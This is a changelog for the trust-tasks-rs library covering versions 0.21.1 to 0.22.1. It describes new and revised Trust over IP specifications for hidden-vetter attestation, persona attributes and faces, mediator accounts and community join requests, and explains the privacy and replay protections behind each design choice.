- **vetting/attestation**: The four tasks hidden-vetter admission needs ([#618](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/618))

* feat(vetting/attestation): the four tasks hidden-vetter admission needs

  A community can hide which of its vetters vetted an applicant: the vetter
  attests under a blind class credential, the applicant proves that k distinct
  holders of one attested it, and the community counts the proof with the rule
  it already counts named statements with. What was missing was the wire.

  Four specifications, and the split between them is the design:

  - vtc/vetting/vetters/pcs-root — a vetter enrols for a class label. The
    community checks its own records (a live vetter grant, no credential under
    this label yet, the identifier it was bound to) and signs a commitment it
    cannot open. Being named happens here, once per label, and nowhere else on
    the path.
  - vtc/vetting/vetters/pcs-tokens — the vetter draws its tick of attestation
    tokens, unconditionally and at a published rate. A draw that tracked demand
    would report activity, which is what the exchange exists to hide; the quota
    is the community's to enforce, never the asker's restraint.
  - vetting/attestation — vetter to applicant, carrying the facts of the session
    and no issuer. The delivering identity is deliberately NOT what makes it
    count, and a consumer is told not to record it beside the attestation: that
    would recreate, in the applicant's own store, the link the exchange removes.
  - vtc/vetting/pcs-challenge — the applicant asks the community for the
    single-use nonce its proof must bind. Without it a proof verifies as often
    as it is submitted, and the second submission counts as readily as the first.

  vetting/attestation declares identifierScope: any. Nothing in it needs a
  reusable identifier — the community never sees the document, and the applicant
  only needs the identifier the session was held under — so a pair that runs the
  whole vetting exchange pairwise loses nothing.

  Bindings regenerated for all four languages; conformance checks agree.



## [0.22.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.22.0...trust-tasks-rs-v0.22.1) — 2026-09-23


### Added

- **persona**: Attribute/get — read one attribute, by identifier ([#616](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/616))

The family had no narrow read, and the shape of the workaround is the
  argument for the task. A client revealing one value called
  `persona/attribute/list` with a `typePrefix` and `includeValues`, then
  filtered to the id it already held — so showing one email address
  decrypted and returned every email address the holder has, and the audit
  trail recorded a listing of the pool rather than a decision about one
  fact.

  - Values are withheld unless asked for, and a `sensitivity: high` value
    needs a second flag, on the same two-step as `attribute/list`. A
    withheld value is stated (`valueWithheld`), never left to inference: a
    consumer reading an absent value as "there is none" shows the holder an
    empty field where their passport number is.
  - `version` reads a retained earlier version, which is what makes "what
    did I show them in March" answerable — a disclosure record and a pinned
    entry both name one. A purged version is `versionPurged`, never a
    silent fall back to the current value.
  - `retainedVersions` names the versions still held, so a holder deciding
    whether to purge can see what purging would take away rather than being
    asked to make an irreversible decision blind.

  One identifier, never a list: a maintainer that accepted several would
  recreate the enumeration the task exists to avoid, one call later.



## [0.22.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.21...trust-tasks-rs-v0.22.0) — 2026-09-23


### Added

- **persona**: An arrangement of faces is a world, not a facet ([#610](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/610))

`face` and `facet` share a stem and name different things — a projection
  of the pool, and an arrangement of those projections. Every consumer's UI
  had already resolved it by saying "world" on screen while the wire said
  facet, which leaves the collision in place for anyone reading both.

  - `persona/world/{put,list,delete}/1.0` — the same tasks, with `facetId`
    as `worldId`. `persona/facet/*` is retired, `supersededBy` the new
    slug, so documents already issued stay verifiable.
  - `persona/correlation/analyze/1.1` — `facetId`, `facetIds` and
    `crossesFacets` become `worldId`, `worldIds` and `crossesWorlds`. A
    breaking rename carried as a MINOR increment, which SPEC §5.2 permits
    for a `draft`. 1.0 is retired in its favour.
  - `_shared/0.1` gains `WorldColour`, the same eight colours.
    `FacetColour` stays because a retired specification's schema is frozen
    and still references it.

  Nothing else moves: same members, same semantics, same error codes.
  `facet` survives elsewhere in the registry in its ordinary English sense
  (a facet of a trust record, of an account) and is left alone.



### Fixed

- **persona**: Local/profile/put answers the correlation index only to the holder ([#609](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/609))

`correlation.matchesPoolValue` is a yes/no on "does the holder hold this
  exact value anywhere", computed from the agent-wide index — and the task
  is context-scoped, so the response handed that answer to any caller
  authorized in one context.

  A caller that can write is a caller that can guess: one value per write,
  unbounded, each answer confirming or eliminating one. No value crosses
  the boundary and none needs to — for a name, an address or a date of
  birth, confirmation is disclosure, and the guesser is inside a single
  context learning about all of them.

  So `correlation` becomes conditional: a maintainer MUST include it only
  for a caller authorized to read across the holder's contexts, and MUST
  omit the member entirely otherwise. Omit rather than soften — a coarser
  signal is still an oracle, only a slower one. The holder is still owed
  the warning that a throwaway is reusing a real value, through an audit
  entry or the holder-reach correlation task.

  The schema's own description said the index is answerable "only to the
  holder" while this response answered it to anyone in the context. The
  prose and the conformance rules now say what that means for this member.



## [0.21.21](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.20...trust-tasks-rs-v0.21.21) — 2026-09-22


### Added

- **vtc/vetting/vetters/show**: A by-DID vetter status lookup ([#603](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/603))

* feat(vtc/vetting/vetters/show): a by-DID vetter status lookup

  The vetter listing omits a vetter with no published profile and one whose
  grant was revoked in exactly the same way: both are simply absent. So an
  applicant whose vetter has gone quiet cannot tell which happened, and a
  vetter cannot check their own standing at all. The only way to find out
  today is to read the grant credential's status list, which needs the
  credential in hand.

  `vtc/vetting/vetters/show/0.1` answers by DID with one of `live`, `revoked`,
  `expired` or `none`, plus the grant id, the timestamp that ended or will end
  it, and — for a live grant — whether the vetter is listed, which is what
  separates "unlisted by choice" from "not a vetter".

  A new task rather than a `status` member on the listing response: adding a
  member to an existing response breaks consumers that reject unknown members,
  and the two answer different questions.

  `revoked` outranks `expired` where both hold, because withdrawal and lapse
  are different statements. `none` deliberately does not distinguish a
  non-member from a member who is not a vetter — the caller asked about
  vetting — and the revocation reason is not carried at all, including through
  `ext`.

  Rust, TypeScript and Go bindings regenerated.



## [0.21.20](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.19...trust-tasks-rs-v0.21.20) — 2026-09-22


### Specifications

- **messaging/account**: Opt-in lifetime counters on account/get and account/list ([#602](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/602))

Account gains an optional stats object: messages and bytes sent and
  received over the account's lifetime, each split by wire protocol. A
  mediator returns it only when the request sets includeStats, for the same
  reason includeActivity exists — generated clients reject unknown members,
  so a requester that did not ask must never see them.

  Every counter is optional: a mediator reports what it keeps, and an absent
  counter was not kept rather than zero.



## [0.21.19](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.18...trust-tasks-rs-v0.21.19) — 2026-09-22


### Added

- **specs**: Add the ExtCritical framework def, and open vetting requirements to ext ([#600](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/600))

A community publishing an admission mode the join manifest does not
  enumerate has had two options: put the parameters in an undeclared
  member of `vetting` and watch them vanish, or wait for a version of the
  manifest that names them. This adds the third.

  framework 0.4 (specs/_framework/0.4/framework.schema.json)
    Additive over 0.3: `Ext` and `DigestMultibase` carried forward
    unchanged, `ExtCritical` new — the array naming the `ext` namespaces
    a consumer must understand or refuse, per the framework change in
    trustoverip/dtgwg-trust-tasks-spec#23. Neither rule it carries is
    checkable by JSON Schema: that an entry names a namespace present in
    the sibling `ext` is checkable only against that sibling, and whether
    a namespace is load-bearing is not a schema question. The $def says
    so, and both are consumer-side checks.

  vtc/join-requests/manifest 0.2 (draft, edited in place per SPEC §5.2)
    `vetting` gains `ext` and `extCritical`, and this draft's framework
    $refs re-pin from 0.2 to 0.4, errata-style.

    `vetting` was already `additionalProperties: true`, so an undeclared
    member always validated. Validating is not arriving: a generated type
    names the members the schema declares and drops the rest, so the
    member was parsed and discarded, and discarded again on the
    re-serialization `requirementsDigest` is computed over — a reader
    recomputing the digest from what it parsed got a value that did not
    match what it was sent. A declared member survives both.

    A new response example shows a criterion carrying hidden-vetting
    parameters under a namespace it controls, marked critical because an
    applicant that ignored it would gather named statements and present
    them to a criterion whose purpose is that it never receives them. Its
    `requirementsDigest` is the real value for the criterion as printed.

  Generated bindings regenerated: 472 specs across TypeScript, Rust, Go
  and Dart all agree. `npm run validate` passes 472 specs; the manifest's
  validate-gated fixtures run 5 tests; `cargo test --workspace` is 927.



### Documentation

- **specs**: Sign examples with eddsa-jcs-2022 ([#599](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/599))

* docs(specs): sign examples with eddsa-jcs-2022

  30 draft specifications' examples carried "cryptosuite":
  "eddsa-rdfc-2022", while the reference ecosystem signs with
  eddsa-jcs-2022. Both suites are conformant, but implementers copy
  examples, and the two canonicalize differently. Raised by NAOMS against
  acl/change-role/0.1 (framework spec PR #21 makes the same fix to the
  framework's own examples).

  Editorial, made in place per CONTRIBUTING-SPECS: examples only, no
  schema or wire change, no version folder. The 20 retired specifications
  that carry the same example are frozen (SPEC §6.4) and left as they are.



## [0.21.18](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.17...trust-tasks-rs-v0.21.18) — 2026-09-22


### Specifications

- **messaging/account**: Opt-in activity timestamps on account/get and account/list ([#594](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/594))

Account gains optional lastReceivedAt (the last message accepted for it,
  may lag by up to 60 s) and lastAuthenticatedAt (its last completed
  authentication), both Unix epoch seconds. A mediator returns them only
  when the request sets includeActivity: generated clients reject unknown
  members, so a requester that did not ask must never see them.



## [0.21.17](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.16...trust-tasks-rs-v0.21.17) — 2026-09-22


### Added

- **persona**: Wear a face without naming a persona DID ([#589](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/589))

Design note (VTI docs/05-design-notes/persona-context-first.md) §9.7: a
  holder should say "wear this face here", not bring a DID.



## [0.21.16](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.15...trust-tasks-rs-v0.21.16) — 2026-09-22


## [0.21.15](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.14...trust-tasks-rs-v0.21.15) — 2026-09-22


### Added

- **persona**: Derived provenance, and endorsements as inventory ([#582](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/582))

Design note (VTI docs/05-design-notes/persona-context-first.md) §5.7.

  Provenance gains `derived` {source, derivedAt}: a value taken from a
  source the holder connected or supplied — a code-hosting profile, an
  uploaded CV — that the holder did not type and no issuer signed. It is
  the holder's claim that the source said so, and a consumer must not
  present it as attested. `source` names the KIND of source (`github`,
  `cvUpload`), never a handle or URL: provenance reaches the verifier, and
  a handle there would disclose an identifier the holder never chose to
  share. For how strongly a disclosed value identifies the holder the
  kinds rank credentialBacked > derived > selfAsserted. The preview's
  provenance enum gains `derived`.

  Attribute gains `endorsements`: vault ids of credentials in which a
  third party endorses the value. Inventory, not evidence — a vouched
  self-assertion is still self-asserted, and folding a vouch into
  provenance would render it as attested. Not disclosed with the value.
  attribute/put takes it and refuses an id the vault does not hold
  (`endorsementNotFound`).

- **spec**: Vtc/invitations/deliver/0.1 — get an invitation to the DID it admits ([#581](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/581))

Keyring VTI-21 and VTI-32. `vtc/invitations/issue` returns the signed
  invitation to the inviter once, and nothing carried it further: an
  invitee was reached only by whatever the inviter improvised, and the
  credential is too large for a QR code.

  This task delivers an issued invitation over the credential-exchange
  family the framework already has. On `message` the community sends a
  `credential-exchange/offer` to the invited DID over a transport it
  advertises (`noRoute` if none); on `offer` it returns the OID4VCI offer
  for the inviter to hand over — small, because it names the credential
  rather than containing it. Either way the invitee redeems with
  `credential-exchange/request`, and the credential is released only for a
  key-binding proof by the invited DID's key, so a photographed QR code
  admits no one else. At most one offer per invitation is live; the
  invitation credential never appears in this task's response.

  Bindings regenerated for Rust, TypeScript, Go and Dart.



## [0.21.14](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.13...trust-tasks-rs-v0.21.14) — 2026-09-22


### Added

- **persona**: Where a face may be worn, where it is, and what it has done ([#577](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/577))

* feat(persona): where a face may be worn, where it is, and what it has done

  Design note (VTI docs/05-design-notes/persona-context-first.md) §5.4 and
  §9.6, and `until` on compose.

  FaceReach — a pool face may carry `reach`: `{kind: anywhere}` (the
  default, and what absent means) or `{kind: only, contextIds: [...]}`.
  binding/set refuses to wear a face outside it (`outsideReach`), and
  profile/put refuses to narrow it past a context the face is worn in now
  (`boundOutsideReach`, naming them). A tagged object rather than a bare
  context list, so "unrestricted" and "nowhere" cannot be confused: `only`
  needs at least one context, and nowhere is a retired face.

  persona/profile/usage/1.0 — where one face is worn now, with each
  binding's `until` and the face's reach beside them. Holder-only: it is
  the map of which personas are one face.

  persona/profile/timeline/1.0 — one face's history joined, oldest first:
  composed, worn, unworn, expired, disclosed, valueChanged, promoted,
  retired, reinstated. Never a value and never a private label. A
  maintainer records from now on what it would not otherwise keep — a
  binding taken off leaves no trace in the one that replaces it — and may
  omit what happened before and left no record.

  profile/compose takes `until`, for the face composed at the door of a
  conference; `untilNotFuture` refuses one in the past or without a
  personaDid.



## [0.21.13](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.12...trust-tasks-rs-v0.21.13) — 2026-09-22


### Added

- **rs**: Emit each specification's declared error codes ([#575](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/575))

A specification's `errorCodes` front matter (SPEC §7.3 item 9) never reached
  the Rust bindings, so an implementation could only spell a declared extended
  code as a string literal, and nothing checked the literal was a code the
  specification declares — or that the service emitted the codes it declares at
  all. Downstream, that let `vtc/join-requests/withdraw/0.1` ship answering both
  of its declared codes as a bare `taskFailed` with every gate green
  (OpenVTC/verifiable-trust-infrastructure#1600).

  `trust-tasks-codegen` now emits, for every generated module:

  - `pub const ERROR_CODES: &[DeclaredErrorCode]` — the declarations in order,
    empty when the specification declares none;
  - `pub mod error_codes` (when it declares any) — one `DeclaredErrorCode`
    constant per code, named for its local part in SCREAMING_SNAKE_CASE
    (`vtc/join-requests/withdraw:notFound` -> `error_codes::NOT_FOUND`), with the
    declared `meaning` as its rustdoc;

  and `schema_index::error_codes_for(type_uri)` serves the same slice by bare
  request Type URI, so a consumer can derive a declared-vs-emitted census rather
  than hand-maintain one. `Some(&[])` (declares nothing) and `None` (unknown URI)
  are distinct answers.

  `DeclaredErrorCode` is a new `#[non_exhaustive]` type carrying `code` (the
  fully qualified wire string, usable in a `const`) and `retryable` (as
  declared), with `namespace()`, `local()` and `matches(&TrustTaskCode)`. It
  converts infallibly into `TrustTaskCode`, and into `ErrorPayload` with the
  declared `retryable` rather than the §8.5 default. There is deliberately no
  `PartialEq<DeclaredErrorCode> for TrustTaskCode`: a second `PartialEq` impl
  makes every existing `assert_eq!(code, StandardCode::X.into())` ambiguous.

  The generator refuses a declaration whose code does not parse, whose namespace
  is neither the slug nor a path prefix of it (§8.5 rule 2), or whose local part
  collides with another declaration's constant. `check-bindings` now compares
  every Rust `ERROR_CODES` against the front matter, re-derived independently
  (891 codes across 464 modules). TypeScript, Go and Dart do not emit error codes
  yet; CLAUDE.md records that as the follow-up.

  Additive only: new items, a new type and new `From` impls.



## [0.21.12](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.11...trust-tasks-rs-v0.21.12) — 2026-09-21


### Added

- **trust-task-discovery**: Publish 0.2 with a three-part frameworkVersion ([#571](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/571))

trust-task-discovery/0.1's response admits frameworkVersion only as
  MAJOR.MINOR, so a responder cannot advertise a framework release as the
  framework has written it since 0.4.0 (SPEC §5.1.1) — 0.6.0, or a later
  PATCH. Widening 0.1 in place would make every 0.1 discoverer that
  validates the response reject a conforming one, so this is 0.2.

  - specs/trust-task-discovery/0.2: identical to 0.1 except the response's
    frameworkVersion is MAJOR.MINOR.PATCH; adds "Relationship to 0.1"
    (answer each version in the version asked; discoverers SHOULD ask 0.2)
    and the four Security & Privacy sub-sections. Bindings generated.
  - trust-tasks-rs: DiscoveryRegistry::respond_to_v0_2; the configured
    release is held three-part and written MAJOR.MINOR in a 0.1 response.
    Default "0.2" (stale) -> "0.6.0".
  - trust-tasks-https: with_discovery/enable_discovery answer both 0.1 and
    0.2, and advertise both.
  - trust-tasks-dart-https: enableDiscovery answers both versions; default
    frameworkVersion '0.5' -> '0.6.0'; example asks in 0.2.

- **persona**: Retire a face, warn before deleting one, and let a binding end on its own ([#570](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/570))

Removing a face means one of three things to the person doing it, and
  the family had tasks for two: "not here" (a null binding/set) and "gone"
  (profile/delete). This adds the middle one.

  persona/profile/retire/1.0 — stop being a face everywhere and keep it.
  Every binding to it is cleared and reported, it drops out of pickers and
  default listings (profile/list `includeRetired`), and binding/set and
  local/binding/set refuse it (`profileRetired`). Values and disclosure
  history are kept. persona/profile/reinstate/1.0 undoes it and binds
  nothing: wearing a face in a context is decided in that context.
  Profile gains `status` and `retiredAt`.

  profile/get and profile/delete return `disclosedTo` {partyCount,
  contextCount}, and the delete spec tells a producer to show it before
  sending: deleting a face does not un-tell anyone.

  binding/set and local/binding/set take `until`; binding/get and
  binding/list return it. At expiry the binding clears and, when the face
  is then worn nowhere, it is retired — never deleted, and never retired
  while another context still wears it. `untilNotFuture` refuses a past
  `until` or one with a null profileId.



## [0.21.11](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.10...trust-tasks-rs-v0.21.11) — 2026-09-21


### Added

- **persona**: Compose a face where it is asked for, and promote a local value ([#569](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/569))

* feat(persona): compose a face where it is asked for, and promote a local value

  persona/profile/compose/1.0 — a holder composes a face for one context
  at the moment the context asks for one, from values typed there and
  attributes already held, and may wear it in the same act. Local by
  default: a typed value stays in the face and enters no pool unless the
  claim says `share: pool`, in which case the maintainer references a pool
  attribute holding exactly that value, creating one only when none
  exists. Where the face lives follows from its claims — every claim local
  makes a context-local face, anything pooled makes a pool face — so there
  is no scope parameter a producer could set wrongly.

  persona/attribute/promote/1.0 — the deliberate widening: named entries
  of a context-local face become pool attributes, and the face moves above
  contexts with its id, order, slots and bindings unchanged. One-way,
  because the pool attribute may by then be presented elsewhere; the step
  order is specified so a failure part-way leaves the local face worn and
  a retry completes it.

  Both holder-authorized and unscoped. Design: VTI
  docs/05-design-notes/persona-context-first.md §2.1, §5.3.



### Specifications

- Generate SPEC.md from the canonical framework specification ([#559](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/559))

SPEC.md was a hand-ported copy of trustoverip/dtgwg-trust-tasks-spec,
  and had drifted: it lacked #14's versioning sections (Document Status,
  three-part framework versions, ratification), among others. It is now an
  output.

  - scripts/generate-framework-spec.mjs assembles the canonical Spec-Up-T
    sources (specs.json markdown_paths + term definitions), numbers the
    headings in canonical order, rewrites named anchors to numbered ones,
    and emits legacy anchors as aliases. --check fails on drift.
  - scripts/framework-spec-legacy-anchors.json maps every anchor of the old
    hand-maintained copy to its canonical section, so existing links keep
    resolving (generator rejects an alias that collides with a heading).
  - build-registry: every /SPEC.md#… link in spec and binding prose,
    including the bindings' absolute GitHub links, must name a section or
    alias. Found 15 links broken before this change; fixed.
  - deploy.yml regenerates SPEC.md from canonical main before the build, so
    trusttasks.org serves the latest canonical text, and redeploys daily and
    on workflow_dispatch / repository_dispatch (framework-spec-updated).
  - Canonical order moves Terminology to §3, Conformance to §17, and the old
    §10-§13 (Security & Privacy, Discovery, Task control, References) to
    §12/§13, §10, §11 and §18. Qualified references ("SPEC §N", "SPEC.md §N",
    links to SPEC.md) are rewritten across specs, bindings, docs, scripts and
    library comments; bindings regenerated.
  - CLAUDE.md, CONTRIBUTING-SPECS.md, README and the website point framework
    changes at the canonical repository.



## [0.21.10](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.9...trust-tasks-rs-v0.21.10) — 2026-09-21


### Added

- **messaging**: Add mediator queue, message, stats and traffic-monitor specifications ([#549](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/549))

Ten new messaging/* tasks (all 0.1, draft) so a mediator can be operated
  entirely through Trust Tasks — by an administrator across every account, or
  by an account controller over its own queues — instead of the REST
  `/admin/status`, `/purge` and `/queue/status` routes and the retired DIDComm
  admin protocols.



## [0.21.9](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.8...trust-tasks-rs-v0.21.9) — 2026-09-21


### Added

- **vtc**: A community can ask an applicant to tell it about themselves ([#543](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/543))

From the persona context-first design note (verifiable-trust-infrastructure,
  docs/05-design-notes/persona-context-first.md §5.2): a join manifest could
  ask only for credentials, so a community wanting a display name and a
  country had nothing to put on the "what's required" screen, and nothing
  connected the join ceremony to the applicant's persona.

  All additive, no new versions:

  - vtc/join-requests/manifest/0.2: optional `requestedAttributes` --
    claim types (never values), each `required` (default true) with a
    `purpose` shown to the applicant. Outside every criterion, so no
    requirementsDigest covers it. Answers are self-asserted: a community
    MUST NOT describe one as verified or decide as if it were; a community
    needing an attested value asks for a credential instead.
  - vtc/join-requests/submit/0.2: optional `attributes` -- [{type, value}],
    bound to the applicant by the document proof. New codes
    attributesMissing (a required one is absent) and attributesUnrequested
    (a type the manifest does not request -- refused rather than stored, so
    an over-sharing client cannot leave data with a community that never
    asked). SHOULD be sent through the applicant's own disclosure path so
    their record of what they told whom includes it.
  - vtc/_shared JoinRequest: optional `attributes`, so show and list carry
    the answers to reviewers, as the applicant's own statement.

  Bindings regenerated in Rust, TS, Go and Dart.



## [0.21.8](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.7...trust-tasks-rs-v0.21.8) — 2026-09-21


### Added

- **persona**: Honest pins, purge-version, and entry slots ([#538](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/538))


## [0.21.7](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.6...trust-tasks-rs-v0.21.7) — 2026-09-21


### Specifications

- **persona**: Lifecycle answers — disclosure currency, edit reach, binding label ([#533](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/533))

Additive members on existing 1.0 schemas, plus normative prose. From the
  persona context-first design note (verifiable-trust-infrastructure,
  docs/05-design-notes/persona-context-first.md, sections 3.2, 3.4, 9.2, 9.3).



## [0.21.6](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.5...trust-tasks-rs-v0.21.6) — 2026-09-21


### Added

- **vtc/join-requests/supplement**: Let a deferred applicant answer, instead of starting over ([#526](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/526))

Keyring finding KR-03, the half not closed by `join-requests/withdraw/0.1`
  ([#518](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/518)). A community that cannot decide a request on what it was given defers it
  and says what more it needs — and until now the applicant had nowhere to put
  the answer. The request stays open, `join-requests/submit`'s dedup rule refuses
  a second application, and the only ways out are to withdraw (discarding the
  vetting already gathered) or to wait for a retention sweep neither party
  controls. A deferral was a dead end dressed as a question.

  This task is the answer: the applicant re-presents against the request that
  already exists, the community re-runs its admission policy, and returns a fresh
  verdict.

  ## The response is submit's response

  `{requestId, verdict}` over the shared `Verdict`, exactly as
  `join-requests/submit/0.2` returns. A supplement has precisely the outcomes a
  submission has — including a further `requestMore`, because the community is
  entitled to still not be satisfied, and including `deny` — so a client that can
  read one reads the other with no second code path.

  ## Three decisions that had a tempting wrong answer

  **The presentation replaces, it does not accumulate.** Merging a new
  presentation with the old one produces a claim set the applicant never
  presented and never signed as a whole, covered by no single proof; a consumer
  could not then say what the applicant actually asserted at the moment it
  admitted them. The cost is that the applicant re-presents everything rather
  than only the shortfall, so the spec tells a deferring community to describe
  the whole requirement in its `presentationDefinition`.

  **Replacement governs the presentation and nothing else.** Vetting attestations
  are attached to the request, not to the presentation, and a consumer MUST NOT
  discard them when the presentation is replaced. A vetter who has already
  attested does not attest again because the applicant answered a question about
  a credential. This is what makes supplementing meaningfully different from
  withdraw-and-resubmit, which throws that work away.

  **A merely-queued request cannot be supplemented** — `notAwaitingEvidence`, a
  precondition and not an authorization rule. A `refer`red request waits on the
  community, not on the applicant; accepting new evidence into it would replace
  what a maintainer is reviewing underneath them, leaving the document they were
  reading no longer the one they were asked to decide. An applicant who wants to
  change a request nobody asked them to change withdraws and submits afresh,
  which is visible to everyone.

  ## Other declarations

  Authorization is ownership, as on withdraw: the proven issuer must be the
  applicant on the request, which is the whole entitlement because an applicant
  holds no membership or capability. `notFound` covers both "no open request" and
  "not yours", so the task cannot be used to probe which request ids exist.

  `issuedAt` is REQUIRED because a supplement is replayable in a way a submission
  is not: the request it targets outlives it, so a replay re-runs the policy
  against evidence the applicant has since replaced and can overwrite a newer
  verdict with an older one.



## [0.21.5](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.4...trust-tasks-rs-v0.21.5) — 2026-09-20


### Added

- **vtc/join-requests**: Withdraw/0.1 — an applicant closes their own request ([#518](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/518))

An applicant whose request is answered `requestMore` has no way to end it.
  The community holds it open, the applicant cannot submit another, and the
  only thing that resolves it is a retention sweep neither party controls.

  The registry already assumed this task existed: `join-requests/status/0.1`
  lists `withdrawn` among the states it can report, and nothing could reach
  it. This is the task that does.

  Modelled on `members/self-remove/0.1` — the same shape of act, a subject
  exercising authority over their own record — and scaffolded with
  `npm run new-spec` rather than copied from it, per CONTRIBUTING-SPECS.md.

  Three things worth review:

  **`requestId` is OPTIONAL**, following `join-requests/status/0.1` and for
  the same reason: an applicant whose submit response was lost never received
  an id, and would otherwise have no way to reach their own request. A
  consumer given one MUST prefer it over inferring the request from the
  caller.

  **`issuedAt` is REQUIRED for a reason specific to this task**, beyond the
  §7.3 item 17 floor. An applicant may withdraw and then apply again — that
  is the point of it — so a captured withdrawal replayed later does not
  repeat a harmless act: it closes the *next* request, which the applicant
  never withdrew. The two documents are identical apart from when they were
  issued.

  **`notFound` deliberately conflates "no open request" with "not yours"**,
  so a caller cannot probe whether a given request id exists on a community.
  `alreadyDecided` is kept distinct because an applicant is entitled to know
  the outcome of their own request, and because retrying will never change
  it.

  Bindings regenerated for all four targets; `check-bindings` reports 452
  specs against 452 TypeScript, 447 Rust, 452 Go and 452 Dart modules, all
  agreeing. No version or changelog edits — release-plz owns those here.



## [0.21.4](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.3...trust-tasks-rs-v0.21.4) — 2026-09-19


### Added

- **vta/contexts**: Preview the whole subtree a delete destroys, and report host copies it could not remove

Deleting a context deletes its sub-contexts and everything they hold, to any depth. Neither vta/contexts/delete/1.0 nor its preview said so, and the preview had nowhere to say what the cascade would reach.

  vta/contexts/preview-delete/1.0 gains subContexts, with the existing arrays defined as the union over the whole subtree. The narrower reading — preview the named context alone — is the natural one and is dangerous: a context whose children hold keys and DIDs previews as holding nothing, and a caller deciding whether the delete needs force decides about the wrong thing.

  vta/contexts/delete/1.0 gains daemonCleanupErrors, the subtree-wide form of the daemonCleanupError that vta/webvh/dids/delete/1.0 already reports for a single DID, and now requires that a did:webvh DID in the subtree be deleted the way that task deletes one — published log removed from its hosting server, credentials revoked, authority withdrawn. Removing only the local record is not a deletion: the log keeps resolving for every party except its owner, and the records that could remove it are the ones just destroyed.

  Both members are optional and additive; the refusal and cascade prose describes behaviour that was already implemented but unstated.



## [0.21.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.2...trust-tasks-rs-v0.21.3) — 2026-09-17


### Added

- **vta/did-templates**: A template can declare which algorithms its keys use ([#508](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/508))

* feat(vta/did-templates): a template can declare which algorithms its keys use

  Adds `vta/_shared/0.2/did-template.schema.json` and `create`, `update`, `get`
  and `list` at `3.0`. A template's `keys` block names each key slot's purpose and
  its acceptable algorithms, most preferred first:

      "keys": {
        "signing": { "purpose": "signing", "algorithms": ["mldsa44", "ed25519"] },
        "ka":      { "purpose": "keyAgreement", "algorithms": ["x25519"] }
      }

  A list rather than a single value because a fleet does not migrate atomically:
  that says mint ML-DSA-44 where the implementation can and Ed25519 otherwise, so
  one template serves a VTA with post-quantum support and one without.

  ## Why a new shared version rather than an edit

  `DidTemplate` lives in `_shared/0.1`, which the shipped 1.0 and 2.0 specs
  reference. Editing it in place would retroactively change what those versions
  mean, which is what versioning exists to prevent. `_shared/0.2` follows the
  precedent `credentials` and `device` already set, and 1.0/2.0 keep pointing at
  0.1.

  ## Why four task families, not two

  `create` and `update` carry a `DidTemplate`; `get` and `list` return a
  `DidTemplateRecord`, which flattens the same fields. A stored v2 template
  fetched through `get/2.0` would fail validation, so all four move together —
  otherwise the template can be written and not read back.

  ## The change is breaking, for a stronger reason than expected



## [0.21.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.1...trust-tasks-rs-v0.21.2) — 2026-09-16


## [0.21.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.21.0...trust-tasks-rs-v0.21.1) — 2026-09-16


### Added

- **vta/backup**: Chunked transfer over Trust Tasks for DIDComm/TSP-only agents ([#474](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/474))

`vta/backup/*/1.0` required every descriptor to carry `transportUrl` and
  `transportToken`, so an agent reachable only over DIDComm or TSP could
  answer an export or import with nothing but `transportUnavailable`. This
